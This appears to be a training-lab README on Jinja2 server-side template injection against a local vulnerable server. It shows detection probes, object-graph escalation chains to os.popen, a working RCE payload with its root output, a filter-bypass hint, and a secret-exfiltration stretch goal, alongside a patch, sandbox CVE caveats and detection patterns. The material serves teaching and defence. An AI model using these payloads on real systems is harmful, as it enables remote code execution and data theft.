# Lab 07.3 — Server-side template injection: Jinja2 → RCE

**Difficulty:** ★★★☆☆ · **Time:** 45–75 min · **Port:** 19073 · **Deps:** `jinja2` (`test.sh` creates `.venv` from `requirements.txt`)

## Goal
`GET /greet?name=` builds a Jinja2 template by concatenating `name` into the template **source**. You will detect the injection, fingerprint the engine, walk Python's object graph to `os.popen`, and run `id`. Then you will fix it by passing data through the render context, with a `SandboxedEnvironment` as defense in depth.

## Setup
```bash
cd modules/07-injection/labs/ssti-jinja2
python3 -m venv .venv && .venv/bin/pip install -r requirements.txt
.venv/bin/python vulnerable/server.py 19073 &
curl -s "localhost:19073/greet?name=bob"
curl -s "localhost:19073/greet?name=%7B%7B7*7%7D%7D"     # {{7*7}}
```

## Steps
1. **Detect:** `{{7*7}}` → `49` means evaluation, not just reflection (that would be XSS). Also try `${7*7}`, `<%= 7*7 %>`, `#{7*7}` to fingerprint other engines.
2. **Fingerprint:** `{{7*'7'}}` gives `7777777` in Jinja2 (Python string repetition) and `49` in Twig.
3. **Escalate:** from any reachable Python object, get to a module that imported `os`:
   - `cycler.__init__.__globals__.os` (a Jinja2 global function's module namespace)
   - `lipsum.__globals__['os']`
   - generic: `''.__class__.__mro__[1].__subclasses__()` → find a class whose `__init__.__globals__` has `__builtins__` → `__import__('os')`.
4. Patch, then run `bash test.sh`.

<details><summary>Hint 1</summary>
Everything in Python is an object with attributes, and Jinja2 attribute access (<code>a.b</code>, <code>a['b']</code>) maps onto Python's. Functions have <code>__globals__</code>: the dict of the module they were defined in.
</details>

<details><summary>Hint 2</summary>
Template engines usually expose a few globals (<code>range</code>, <code>cycler</code>, <code>joiner</code>, <code>lipsum</code>, <code>namespace</code>) and, in Flask, <code>config</code>, <code>request</code>, <code>url_for</code>, <code>get_flashed_messages</code>. Each is a starting point for the walk.
</details>

## Solution
**Full walkthrough: [SOLUTION.md](SOLUTION.md)**

<details><summary>Show the solution</summary>

```
GET /greet?name={{ cycler.__init__.__globals__.os.popen('id').read() }}
→ <h1>Hello uid=0(root) gid=0(root) groups=0(root)!</h1>
```
Patch:
```python
env = SandboxedEnvironment(autoescape=True)
GREETING = env.from_string("<h1>Hello {{ name }}!</h1>")   # constant source
body = GREETING.render(name=name)                          # input is data
```
</details>

## Why the patch works
SSTI is code/data confusion one level up: the template source is code, and the render context is data. With a constant template, the attacker's `{{ ... }}` is just a string value. It is printed (HTML-escaped), never parsed. The sandbox is a second line of defense for features that must accept user-authored templates. It intercepts attribute access and blocks underscore/dunder attributes and unsafe callables (verified in this lab: all three payloads raise `SecurityError`).

**Not covered / caveats:** Jinja2's sandbox has had escapes: CVE-2016-10745 (`str.format`), CVE-2019-10906 (`str.format_map`), CVE-2024-56326 (indirect reference to `format`) and CVE-2025-27516 (the `|attr` filter). If users must author templates, prefer a logic-less language (Mustache/Handlebars without helpers, Liquid), run rendering in an isolated worker with no secrets and no network, and keep Jinja2 patched.

## Detection idea
- WAF/app logs: `{{`, `{%`, `__class__`, `__globals__`, `__subclasses__`, `popen` in parameters.
- Process telemetry: the web worker spawning `/bin/sh` (the `popen` call).
- SAST: taint from request input to `Environment.from_string()`, `Template()`, or `render_template_string()` (Flask). Semgrep has ready rules for this.

## Stretch goals
1. Add Flask-style `config` and `request` objects to the context and exfiltrate a fake `SECRET_KEY` without RCE.
2. Bypass a filter that blocks `.` and `_` (hints: `|attr('\x5f\x5fclass\x5f\x5f')`, `request.args` indirection).
3. Port the vulnerable pattern to Node (`ejs`/`pug`/`handlebars`) and compare the escalation path.
